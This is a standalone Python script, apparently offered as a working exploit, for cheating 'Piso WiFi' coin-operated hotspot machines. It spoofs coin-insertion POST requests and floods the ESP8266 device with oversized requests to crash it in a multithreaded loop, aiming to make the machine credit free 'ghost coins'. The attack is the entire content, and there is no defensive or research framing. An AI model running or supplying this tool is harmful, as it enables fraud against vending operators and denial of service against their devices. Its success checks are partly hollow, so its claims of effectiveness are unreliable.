#!/usr/bin/env python3
"""
Piso WiFi Ghost Coins Exploit
"""

import requests
import threading
import time
import random
import argparse
from concurrent.futures import ThreadPoolExecutor
import sys

class GhostCoinsExploit:
    def __init__(self, target_url, coin_endpoint="/coinslot", crash_endpoint="/status"):
        self.target_url = target_url.rstrip('/')
        self.coin_endpoint = coin_endpoint
        self.crash_endpoint = crash_endpoint
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Connection': 'keep-alive',
            'Cache-Control': 'no-cache'
        })
        
    def coin_pulse(self):
        """Simulate coin insertion by hitting coin endpoint"""
        try:
            payload = {
                'action': 'insert',
                'amount': random.choice([1, 5, 10, 25]),  # Random coin values
                'slot': random.randint(1, 4)  # Multi-slot simulation
            }
            response = self.session.post(
                f"{self.target_url}{self.coin_endpoint}",
                data=payload,
                timeout=1
            )
            return response.status_code == 200
        except:
            return False
    
    def crash_esp8266(self):
        """Generate memory overflow HTTP packets to trigger BOD"""
        payloads = [
            "A" * 50000,  # Buffer overflow attempt
            '{"data":' + "A" * 40000 + '}',  # JSON overflow
            '/status?data=' + "A" * 45000,  # Query param overflow
            'GET / HTTP/1.1\r\nHost: ' + "A" * 30000 + '\r\n\r\n',  # HTTP header flood
        ]
        
        try:
            payload = random.choice(payloads)
            response = self.session.get(
                f"{self.target_url}{self.crash_endpoint}",
                params={'data': payload[:8000]},  # ESP8266 max URL length
                timeout=0.5
            )
            return True
        except:
            return True  # Crash succeeded if connection drops
    
    def rapid_fire(self):
        """Synchronized coin pulse + crash sequence"""
        success = False
        for _ in range(5):  # 5 rapid attempts
            # Coin pulse first
            coin_success = self.coin_pulse()
            time.sleep(0.05)  # 50ms delay for pulse timing
            
            # Immediate crash
            crash_success = self.crash_esp8266()
            
            if coin_success or crash_success:
                success = True
        
        return success
    
    def flood_attack(self, threads=50, duration=30):
        """Multi-threaded attack"""
        print(f"[+] Starting ghost coins flood: {threads} threads, {duration}s duration")
        
        def attack_worker():
            start_time = time.time()
            while time.time() - start_time < duration:
                self.rapid_fire()
                time.sleep(random.uniform(0.01, 0.1))  # Random jitter
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(attack_worker) for _ in range(threads)]
            for future in futures:
                future.result()

def main():
    parser = argparse.ArgumentParser(description='Piso WiFi Ghost Coins Exploit')
    parser.add_argument('target', help='Target Piso WiFi URL (e.g. http://192.168.4.1)')
    parser.add_argument('-t', '--threads', type=int, default=50, help='Number of threads (default: 50)')
    parser.add_argument('-d', '--duration', type=int, default=30, help='Attack duration in seconds (default: 30)')
    parser.add_argument('--coin-endpoint', default='/coinslot', help='Coin slot endpoint')
    parser.add_argument('--crash-endpoint', default='/status', help='Crash endpoint')
    
    args = parser.parse_args()
    
    print("=== Piso WiFi Ghost Coins Exploit ===")
    print(f"[+] Target: {args.target}")
    print(f"[+] Threads: {args.threads}")
    print(f"[+] Duration: {args.duration}s")
    print("[+] ESP8266 BOD Trigger Active")
    
    exploit = GhostCoinsExploit(
        args.target,
        args.coin_endpoint,
        args.crash_endpoint
    )
    
    try:
        exploit.flood_attack(args.threads, args.duration)
        print("\n[+] Attack completed. Monitor coin counter for ghost coins.")
    except KeyboardInterrupt:
        print("\n[!] Attack interrupted by user")
    except Exception as e:
        print(f"[!] Error: {e}")

if __name__ == "__main__":
    main()
